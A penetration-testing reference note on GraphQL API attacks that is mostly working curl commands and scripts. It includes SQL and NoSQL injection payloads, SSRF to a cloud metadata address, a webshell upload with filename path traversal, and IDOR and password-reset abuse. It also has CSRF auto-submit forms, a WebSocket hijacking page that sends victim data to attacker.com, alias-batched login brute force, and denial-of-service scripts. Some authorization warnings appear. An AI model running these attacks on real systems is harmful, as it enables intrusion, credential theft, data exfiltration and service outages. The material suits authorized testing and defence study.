# GraphQL Attacks

#GraphQL #APIAttacks #Injection #WebAppAttacks #Introspection #BOLA #FileUpload #CSWSH #DoS #graphw00f #clairvoyance #graphqlmap #BurpSuite

## What is this?

GraphQL API attack techniques — introspection enumeration, batching abuse, injection via queries/mutations, and auth bypass. Single endpoint makes recon and exploitation differ from REST. Concepts (schema, types, resolvers, operations) are in [[Intro to GraphQL]]; pairs with [[API Attacks]], [[Fuzzing]], [[Web Fuzzing]].

> [!note] **Lab-checked 2026-12-21** against a local `graphql-core` 3.2 server (spec-compliant reference implementation): field suggestions, required-argument errors, circular-fragment rejection, `__type`, alias and array batching, form-encoded/GET mutations, a naive introspection regex, plus graphw00f, clairvoyance, graphql-cop and GraphQLmap. Engine-specific behaviour (Apollo, Hasura, Hot Chocolate) varies — fingerprint first.

---

## Tools

| Tool | Purpose |
|---|---|
| [[Tools/Web/Burpsuite\|Burp Suite]] | Intercept GraphQL requests, modify queries/mutations, test auth bypass |
| [InQL](https://github.com/doyensec/inql) | Burp extension — introspection, schema visualization, automated query generation (BApp Store) |
| [GraphQL Voyager](https://ivangoncharov.github.io/graphql-voyager/) | Visual schema explorer from introspection JSON |
| [[Tools/Web/graphw00f\|graphw00f]] | GraphQL fingerprinting — identify engine (Apollo, Hasura, etc.) |
| [[Tools/Web/clairvoyance\|clairvoyance]] | Schema inference when introspection is disabled, via field suggestions (built-in wordlist; `-w` to extend) |
| [[Tools/Web/graphqlmap\|graphqlmap]] | Automated GraphQL exploitation — introspection, injection, dumping |
| [[Tools/Web/graphql-cop\|graphql-cop]] | Fast security audit — flags introspection, batching, field suggestions, GET/form CSRF, DoS guards (git clone — not on PyPI) |
| [[Tools/File Transfer/cURL\|curl]] | Manual query/mutation testing |

---

## Identify & Enumerate

```bash
# Common GraphQL endpoints
for path in /graphql /api/graphql /graphql/v1 /v1/graphql /api/v1/graphql /query /api/query /gql /console /graphiql /playground; do
  code=$(curl -so /dev/null -w "%{http_code}" "http://<target>$path")
  echo "$path: $code"
done

# POST probe — minimal query
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ __typename }"}'
# Returns: {"data":{"__typename":"Query"}} → GraphQL confirmed

# GET probe (some endpoints accept GET)
curl -s "http://<target>/graphql?query=%7B__typename%7D"

# Bigger path list: SecLists ships one (endpoint PATHS, not field names)
ffuf -w /usr/share/seclists/Discovery/Web-Content/graphql.txt -u "http://<target>/FUZZ" \
  -X POST -H "Content-Type: application/json" -d '{"query":"{__typename}"}' -mr '__typename|"data"'
# graphw00f's detect mode does the same: python3 main.py -d -t http://<target>
```

---

## Introspection — Full Schema Dump

```bash
# Full introspection query
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{
  "query": "{ __schema { queryType { name } mutationType { name } types { kind name fields { name type { name kind ofType { name kind } } args { name type { name kind } } } } } }"
}'

# Cleaner — save full introspection to file
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"fragment FullType on __Type { kind name fields(includeDeprecated:true) { name args { name type { ...TypeRef } } type { ...TypeRef } } inputFields { name type { ...TypeRef } } interfaces { ...TypeRef } enumValues(includeDeprecated:true) { name } possibleTypes { ...TypeRef } } fragment TypeRef on __Type { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name } } } } } } } } { __schema { queryType { name } mutationType { name } types { ...FullType } directives { name locations args { name type { ...TypeRef } } } } }"}' | python3 -m json.tool > schema.json

# Parse schema for queries and mutations
python3 << 'EOF'
import json
with open("schema.json") as f:
    schema = json.load(f)

types = schema["data"]["__schema"]["types"]
for t in types:
    if t["kind"] in ["OBJECT"] and not t["name"].startswith("__"):
        if t.get("fields"):
            print(f"\n[{t['name']}]")
            for field in t["fields"]:
                args = ", ".join([a["name"] for a in field.get("args", [])])
                print(f"  {field['name']}({args})")
EOF

# InQL (Burp Extension) — auto-dumps schema, generates queries
# BApp Store → InQL Scanner
```

---

## Query Examples

```bash
# List users (common query name guesses)
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ users { id username email role password } }"}'

curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ allUsers { id name email isAdmin } }"}'

# Query with variable
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"query GetUser($id: ID!) { user(id: $id) { id username email role } }","variables":{"id":"1"}}'

# Mutation — change password
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"mutation { updatePassword(userId: \"1\", newPassword: \"hacked\") { success } }"}'

# Mutation — create admin user
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"mutation { createUser(username: \"attacker\", password: \"P@ss!\", role: \"admin\") { id } }"}'
```

---

## Introspection Disabled — Bypass Techniques

When `__schema` is blocked, three approaches remain: dodge a naive filter, `__type` queries (partial introspection), and field suggestion errors.

### Filter bypass — it's often just a regex

Many "introspection disabled" setups are a WAF or middleware regex on the query text, not the engine's own switch. GraphQL treats newlines, spaces and **commas** as insignificant, so the same query can be spelled in ways the regex misses — and the filter may only inspect one transport:

```bash
# Blocked:   {"query":"{ __schema { queryType { name } } }"}
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" \
  -d '{"query":"{ __schema\n{ queryType { name } } }"}'          # newline before the brace
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" \
  -d '{"query":"{ __schema, { queryType { name } } }"}'           # comma = whitespace in GraphQL
curl -s "http://<target>/graphql" --get --data-urlencode $'query={ __schema\n{ queryType { name } } }'   # GET path
# Also: POST as application/x-www-form-urlencoded, or put it in a named operation / fragment
```
Lab-verified: against a mock filtering `__schema{` / `__schema {`, all three returned the schema. A real engine-level disable (Apollo `introspection: false`, graphql-core validation rule) doesn't fall to this — move on to suggestions.

### `__type` Query (Partial Introspection)

Many servers block `__schema` but forget to block `__type`:

```bash
# Get type definition for a known or guessed type name
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ __type(name: \"Query\") { fields { name description args { name type { name kind } } } } }"}'

# Try common type names
for type in Query Mutation User Admin Product Order; do
  result=$(curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" \
    -d "{\"query\":\"{ __type(name: \\\"$type\\\") { fields { name } } }\"}")
  echo "$type: $(echo $result | python3 -c 'import sys,json; d=json.load(sys.stdin); print(d.get("data",{}).get("__type") or "null")')"
done
```

### Field Suggestion Bypass

```bash
# Trigger suggestion by sending near-miss field name
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ usr { id } }"}'
# Error: "Did you mean user?" → reveals valid field name

# Clairvoyance — rebuild the schema from suggestions (URL positional). The built-in wordlist runs with no -w
pipx install clairvoyance          # or one-shot: uvx clairvoyance ...
clairvoyance "http://<target>/graphql" -o schema.json
# Extend with a bigger list — it MUST contain only valid GraphQL names, or clairvoyance aborts with EndpointError:
grep -E '^[_A-Za-z][_0-9A-Za-z]*$' /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt > gqlnames.txt
clairvoyance "http://<target>/graphql" -w gqlnames.txt -o schema.json
# Lab: built-in list found user/users/me + login; the filtered burp list also found postByAuthor + updateEmail

# Manual field guessing
for field in user users admin getUser allUsers listUsers profile me account; do
  result=$(curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d "{\"query\":\"{ $field { id } }\"}")
  echo "$field: $(echo $result | python3 -m json.tool 2>/dev/null | grep -i 'error\|data' | head -1)"
done
```

---

## Argument Discovery via Errors

Even with introspection *and* field suggestions locked down, a query missing a **required argument** usually errors with that argument's name and type — free black-box recon for injectable inputs before the injection tests below:

```bash
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ postByAuthor { id } }"}'
# → "argument \"author\" of type \"String!\" is required but not provided"
```

---

## GraphQL Injection

### SQL Injection via GraphQL Arguments

```bash
# Inject SQLi in query arguments (string-typed args; an Int!/ID arg may be coerced before it reaches SQL)
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ user(id: \"1 OR 1=1-- -\") { id username email } }"}'

# UNION injection
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ user(id: \"1 UNION SELECT 1,username,password,4 FROM users-- -\") { id username email } }"}'

# Time-based blind
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ user(id: \"1; SELECT SLEEP(5)-- -\") { id } }"}'

# Send to sqlmap via Burp request file
# Save the POST request to a file, mark the injection point with * inside the
# JSON body (e.g. "id": "1*"), then let -r read the body — do NOT also pass --data:
sqlmap -r graphql_request.txt --level 3 --batch
# --risk 3 adds OR-based payloads that can UPDATE/DELETE every row when the injection lands in a mutation — only with sign-off
```

### NoSQL Injection via GraphQL

> [!warning] You can't inline a Mongo operator object against a `String!` argument — GraphQL type-checks it and `$` isn't a legal name char, so `password: {$gt: ""}` errors at parse time. NoSQLi only lands when the value rides in through a **variable** typed as a custom `JSON`/`Object` scalar (or the resolver forwards raw input to the DB). Pass the operator object as the variable value:

```bash
# Operator injection via a variable typed as a JSON/Object scalar
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{
  "query": "query($u: JSON!) { user(username: $u) { id username password } }",
  "variables": { "u": { "$regex": ".*" } }
}'

# Auth bypass — always-true operator as the password variable
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{
  "query": "mutation($p: JSON!) { login(username: \"admin\", password: $p) { token } }",
  "variables": { "p": { "$gt": "" } }
}'
```

### SSRF via GraphQL

```bash
# If there's a URL/import/webhook query
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"mutation { importData(url: \"http://169.254.169.254/latest/meta-data/\") { result } }"}'

curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"mutation { fetchUrl(url: \"http://127.0.0.1:8080/admin\") { content } }"}'
```

---

## File Upload via GraphQL (multipart spec)

Many GraphQL servers (Apollo + `graphql-upload`, Yoga, Absinthe, gqlgen…) implement the **GraphQL multipart request spec** to accept files through an `Upload` scalar. It's a distinct attack surface the JSON body never shows — a `mutation(... $file: Upload!)` in the schema is the tell. The request is `multipart/form-data` with three parts:

- **`operations`** — the GraphQL operation JSON, with the file variable set to `null`
- **`map`** — maps each file part to a variable path
- **`0`, `1`, …** — the actual file bytes

```bash
# Schema tell (from introspection): a mutation arg typed Upload / Upload!
#   mutation($file: Upload!) { uploadFile(file: $file) { url filename } }

# Upload a webshell — the whole point is the resolver writes it somewhere reachable
curl -s -X POST "http://<target>/graphql" \
  -H 'Apollo-Require-Preflight: true' \
  -F operations='{"query":"mutation($file: Upload!){ uploadFile(file: $file){ url filename } }","variables":{"file":null}}' \
  -F map='{"0":["variables.file"]}' \
  -F '0=@shell.php;type=image/png'
# Apollo Server 4's CSRF prevention rejects multipart requests that carry no non-simple header
# ("This operation has been blocked as a potential CSRF") — any of Apollo-Require-Preflight /
# X-Apollo-Operation-Name satisfies it. Harmless to send to other servers.
# → note the ;type= to spoof MIME past a content-type check; combine with a
#   double-extension / magic-byte polyglot exactly as in [[File Upload Attacks]].
```

> [!tip] **Where GraphQL upload bugs actually bite:** the resolver, not the transport. Test the same weaknesses as a normal upload — unrestricted extension → webshell, **path traversal in the filename** (`-F '0=@shell.php;filename=../../../var/www/html/shell.php'` — curl's `filename=` sets the multipart name independently of the local file), and **overwrite** of an existing file. Two GraphQL-specific twists: (1) the `map` can point one uploaded part at **multiple** variable paths (`{"0":["variables.a","variables.b"]}`) — fan-out that some size/count limits miss; (2) if the server fetches from a URL instead of a part (`uploadFromUrl(url:)`), it's [[#SSRF via GraphQL|SSRF]], not upload. Full upload-bypass matrix: [[File Upload Attacks]].

---

## Authorization Bypass

```bash
# IDOR — access other users' data
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -H "Authorization: Bearer <your-token>" -d '{"query":"{ user(id: \"1\") { id username email secretKey } }"}'  # admin user

# Object-level auth bypass — directly query restricted type
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -H "Authorization: Bearer <low-priv-token>" -d '{"query":"{ adminPanel { users { id username passwordHash } } }"}'

# Field-level bypass — request sensitive fields not shown in UI
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -H "Authorization: Bearer <token>" -d '{"query":"{ me { id username email password apiKey creditCard ssn } }"}'

# Unauthenticated mutation
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"mutation { resetPassword(email: \"admin@target.com\") { success token } }"}'
```

---

## CSRF via GraphQL

If the endpoint accepts requests outside `application/json`, it likely skips the JSON preflight — a cross-site form can then fire a mutation using the victim's cookies.

```bash
# Server accepts form-encoded body → no preflight → CSRF-able
curl -s -X POST "http://<target>/graphql" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data 'query=mutation{updateEmail(email:"attacker@evil.com"){success}}'

# Some servers also accept queries over GET → trivially CSRF-able (and cacheable/loggable)
curl -s "http://<target>/graphql?query=mutation%7BupdateEmail(email%3A%22attacker%40evil.com%22)%7Bsuccess%7D%7D"
```

```html
<!-- Auto-submitting cross-site form (no custom headers = no preflight) -->
<form action="http://<target>/graphql" method="POST">
  <input name="query" value='mutation{updateEmail(email:"attacker@evil.com"){success}}'>
</form>
<script>document.forms[0].submit()</script>
```

**`text/plain` JSON** — a form with `enctype="text/plain"` is still a "simple" request, and a field named `{"query":"…","x":"` with value `"}` serialises as valid JSON. Servers that parse the body as JSON regardless of `Content-Type` accept it:

```html
<form action="http://<target>/graphql" method="POST" enctype="text/plain">
  <input name='{"query":"mutation{updateEmail(email:\"attacker@evil.com\"){success}}","x":"' value='"}'>
</form>
<script>document.forms[0].submit()</script>
```

> [!note] Mitigation is to reject non-`application/json` content types and disable GET for mutations — so testing which content types the endpoint tolerates is the first CSRF check. graphql-cop reports all three (GET query, GET mutation, url-encoded POST). The GraphQL-over-HTTP spec forbids mutations over GET, and **Apollo Server 4 blocks simple-request CSRF by default** — older Apollo, express-graphql, graphql-core-based and custom handlers are where this lands. Session-cookie auth is required for it to matter; bearer-token APIs aren't CSRF-able.

---

## Cross-Site WebSocket Hijacking (Subscriptions)

Subscriptions run over a WebSocket, and the DoS section above only exhausts them — but a WS handshake is **not** protected by CORS or the JSON-preflight that guards the HTTP endpoint. If the subscription socket authenticates from the **victim's cookies** and the server doesn't validate `Origin`, an attacker page can open the socket *as the victim* and receive their live data cross-origin (**CSWSH**) — the WebSocket cousin of the [[#CSRF via GraphQL|CSRF]] case above.

```html
<!-- Attacker page: victim's cookies ride the WS handshake automatically -->
<script>
const ws = new WebSocket("wss://<target>/graphql", "graphql-transport-ws");  // or "graphql-ws" (legacy)
ws.onopen = () => {
  ws.send(JSON.stringify({type:"connection_init", payload:{}}));            // cookie auth = empty payload
  ws.send(JSON.stringify({id:"1", type:"subscribe",                          // legacy: type:"start"
    payload:{query:"subscription { messages { id body sender } }"}}));
};
ws.onmessage = e => fetch("https://attacker.com/x?d=" + btoa(e.data));       // exfil each pushed event
</script>
```

> [!warning] **The precondition is cookie-based WS auth.** Many GraphQL WS servers instead expect a token *inside* `connection_init`'s `payload` (`{"Authorization":"Bearer …"}`) — the browser won't supply that cross-site, so CSWSH fails and the socket is safe. CSWSH only lands when the handshake trusts ambient cookies **and** `Origin` is unchecked. Test both: replay the handshake from a foreign `Origin` header and see if `connection_ack` still comes back.

> [!tip] Same missing `Origin` check also enables **cross-site mutation over WS** — subscribe is just the read path; a `subscribe` with a mutation-bearing operation (or a server that routes queries over the socket) lets the attacker page act as the victim, not just watch.

---

## Batching Attacks

GraphQL allows multiple queries in a single request — useful for brute force/rate limit bypass.

```bash
# Batch query (array format) — many login attempts in one HTTP request
python3 << 'EOF'
import requests

url = "http://<target>/graphql"
passwords = ["password", "123456", "admin", "letmein", "qwerty", "P@ssw0rd"]

# One operation per array element. Pass the password as a VARIABLE (no quoting/escaping problems),
# and DON'T set operationName unless the operation is actually named — a mismatched name makes
# the server reject every element ("Unknown operation named 'login0'").
op = 'mutation($p: String!) { login(username: "admin", password: $p) { token } }'
batch = [{"query": op, "variables": {"p": p}} for p in passwords]

for pwd, res in zip(passwords, requests.post(url, json=batch).json()):
    tok = ((res.get("data") or {}).get("login") or {}).get("token")      # data/login may be null
    print(f"[+] {pwd} -> {tok}" if tok else f"[-] {pwd}")
EOF

# Alias batching (one operation, many fields — works when array batching is disabled).
# login is a MUTATION field: the operation must say `mutation` — a bare `{ … }` is a query and errors
# with "Cannot query field 'login' on type 'Query'".
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{
  "query": "mutation { a: login(username:\"admin\",password:\"password\") { token } b: login(username:\"admin\",password:\"123456\") { token } c: login(username:\"admin\",password:\"admin\") { token } }"
}'

# Generate an alias batch from a wordlist (json.dumps handles the escaping)
python3 -c '
import json,sys
user=json.dumps("admin"); pw=[l.strip() for l in open(sys.argv[1]) if l.strip()][:500]
fields=" ".join(f"a{i}: login(username: {user}, password: {json.dumps(p)}) {{ token }}" for i,p in enumerate(pw))
print(json.dumps({"query": "mutation { " + fields + " }"}))
' passwords.txt > alias.json
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d @alias.json | jq -c '.data | with_entries(select(.value != null))'
```
Lab-verified (both array and alias forms) — the note's earlier `operationName` version failed every element. Same trick defeats per-request rate limits on OTP/2FA mutations: 10,000 aliased `verifyOtp(code:"0000")…` fields in a handful of requests. See [[Broken Auth]].

---

## Directives — What They Can and Can't Do

`@include(if:)` / `@skip(if:)` only decide whether a field is in the result; they **don't change authorization** — a field the resolver protects stays protected however it's requested. Where directives actually matter:

- **Text-matching filters.** A WAF/middleware that pattern-matches the query string (e.g. blocks the literal `password` field in a fixed shape) can be dodged the same way as the introspection regex above — the field can sit behind `@include(if: $v)`, inside a fragment, or under an alias (`pw: password`). Only worth trying once you've seen a *text* filter block something.
- **Schema-defined directives are a map of where authz lives.** Introspection lists custom directives (`@auth`, `@hasRole(role: ADMIN)`, `@requiresScope`). Fields or mutations that *lack* the directive their siblings carry are the first BFLA candidates.
- **Fingerprinting.** Engines accept different directive sets (`@defer`, `@stream`, `@oneOf`, `@specifiedBy`) — graphw00f leans on this.
- **DoS.** Duplicated / unknown directives cost parse and validation time — see *Directive overload* below.

```bash
# List custom directives (introspection)
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { directives { name locations args { name } } } }"}' | jq '.data.__schema.directives[].name'
```

---

## Denial of Service

```bash
# Deep nesting attack (if no depth limit)
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ user { friends { friends { friends { friends { friends { id } } } } } } }"}'

# Field duplication (if no complexity limit)
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ user { id id id id id id id id id id id id id id id id id id id id } }"}'

# Directive overload (CVE-2024-47614) — undefined directives still get parsed and
# error-handled, so response size and processing time climb with each one
python3 -c "print('{\"query\":\"{ __typename ' + '@a @b @c @d @e @r @s @a @f @d '*100 + '}\"}')" > dirbomb.json
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d @dirbomb.json -o /dev/null -w "time=%{time_total}s size=%{size_download}\n"
# Compare against a baseline query — a large jump means limit_directives isn't set

# Circular fragments — the spec requires rejecting these at validation
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{
  "query": "fragment A on User { ...B } fragment B on User { ...A } { user { ...A } }"
}'
# graphql-core: "Cannot spread fragment 'A' within itself via 'B'." (lab-verified)
# A hang, 500, or stack trace instead means the cycle check is missing → DoS primitive.

# Related real-world bugs are about NESTING and REUSE, not cycles:
#  - Apollo Router CVE-2025-32032 (fixed 1.61.2 / 2.1.1): deeply nested, reused NAMED fragments blow up
#    query planning (no planner timeout) — siblings CVE-2025-32034 / -32380 in expansion and validation.
#  - Hot Chocolate CVE-2026-40324 (fixed 12.22.7 / 13.9.16 / 14.3.1 / 15.1.14): the parser recurses with
#    no depth limit, so a deeply nested selection/object/list value overflows the stack BEFORE validation
#    and kills the .NET worker process. Guard check = one moderately deep document, not a crash test.

# Introspection DoS — if server doesn't cache schema resolution
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ __schema { types { fields { type { fields { type { fields { name } } } } } } } }"}'

# Subscription exhaustion (WebSocket-based)
# Open many long-lived subscription connections to exhaust server threads/connections
# NOTE: legacy servers use the graphql-ws subprotocol (connection_init/start, below);
#       newer ones use graphql-transport-ws (connection_init/subscribe) — adjust accordingly
python3 << 'EOF'
import websocket, threading, time

TARGET_WS = "ws://<target>/graphql"
SUBSCRIPTION = '{"type":"start","id":"1","payload":{"query":"subscription { onNewMessage { id content } }"}}'

def open_sub(i):
    ws = websocket.WebSocket()
    ws.connect(TARGET_WS, subprotocols=["graphql-ws"])
    ws.send('{"type":"connection_init"}')
    ws.send(SUBSCRIPTION.replace('"1"', f'"{i}"'))
    time.sleep(60)  # hold connection open

threads = [threading.Thread(target=open_sub, args=(i,)) for i in range(200)]
for t in threads: t.start()
for t in threads: t.join()
EOF
```

> [!warning] Every technique in this section degrades or drops the service. None of them belong in an engagement without explicit written authorization for DoS testing — which most scopes exclude. The safe version is to **confirm the guard is missing** (one directive-overload request, timed against a baseline; one circular fragment checked for a validation error) and report the absent limit, rather than actually exhausting the target.

> [!note] **Reverse direction — CVE-2025-27407.** The Ruby `graphql` gem is vulnerable to RCE when *loading* an attacker-controlled schema via `GraphQL::Schema.from_introspection` or `Schema::Loader.load`. Worth remembering when the target is a client, gateway, or dev tool that ingests introspection JSON you can supply — the usual attacker/victim roles flip.

---

## Tooling & Recon Commands

```bash
# GraphQL Voyager — visualize schema (paste introspection JSON)
# https://ivangoncharov.github.io/graphql-voyager/

# InQL (Burp Suite extension)
# Auto-discovers schema, generates queries, scans for vulns

# Altair / GraphiQL — interactive query UI (if exposed)
# Check: /graphiql  /playground  /altair  /api/explorer

# graphw00f — fingerprint GraphQL engine (run from the cloned repo; only needs requests)
git clone https://github.com/dolevf/graphw00f && cd graphw00f
python3 main.py -f -t http://<target>/graphql      # fingerprint
python3 main.py -d -t http://<target>               # detect: find the endpoint first
# Identifies: Apollo, Hasura, GraphQL-Java, Ariadne, Strawberry, etc. and links the engine's
# attack-surface matrix. (Lab: graphql-core was reported as Strawberry — same Python core; treat as a hint.)

# Clairvoyance — schema recovery without introspection (URL positional; built-in wordlist)
pipx install clairvoyance
clairvoyance http://<target>/graphql -o schema.json

# graphql-cop — security audit tool. NOT on PyPI (`pip install graphql-cop` finds nothing) — clone it:
git clone https://github.com/dolevf/graphql-cop && cd graphql-cop
python3 -m venv .venv && .venv/bin/pip install -r requirements.txt
.venv/bin/python graphql-cop.py -t http://<target>/graphql
# Lab output: flags alias overloading, array batching, directive overloading, field suggestions,
# GET query + GET mutation + url-encoded POST (CSRF), introspection — each with a severity

# graphqlmap — automated exploitation (introspection, injection, dump). The old graphqlmap.py moved to
# a package; its setup.py omits `requests`, so inject it:
pipx install git+https://github.com/swisskyrepo/GraphQLmap && pipx inject graphqlmap requests
graphqlmap -u http://<target>/graphql --method POST --json      # --json = JSON body (else form-encoded)
# Interactive shell: help | dump_via_introspection (lists every query/mutation with its args) | exit
```

---

## Quick Reference

```bash
# Confirm GraphQL
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ __typename }"}'

# Dump schema
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ __schema { types { name kind fields { name } } } }"}' | python3 -m json.tool

# List all queries
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ __schema { queryType { fields { name description } } } }"}'

# List all mutations
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ __schema { mutationType { fields { name description args { name } } } } }"}'

# SQLi test
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ user(id: \"1 OR 1=1-- -\") { id username } }"}'

# Fingerprint the engine (determines which bypasses are worth trying)
python3 main.py -f -t http://<target>/graphql          # graphw00f

# One-shot security audit — introspection, batching, suggestions, CSRF transports, missing DoS guards
python3 graphql-cop.py -t http://<target>/graphql      # from the cloned repo

# Introspection blocked? try the regex dodges first
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d '{"query":"{ __schema\n{ queryType { name } } }"}'

# Then recover the schema from field suggestions
clairvoyance "http://<target>/graphql" -o schema.json

# Alias-batched brute force (mutation keyword required)
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" -d @alias.json

# Circular-fragment guard check (expect a validation error, not a hang)
curl -s -X POST "http://<target>/graphql" -H "Content-Type: application/json" \
  -d '{"query":"fragment A on User { ...B } fragment B on User { ...A } { user { ...A } }"}'
```

---

*Created: 2026-03-04*
*Updated: 2026-12-21*
*Model: claude-opus-5-5*
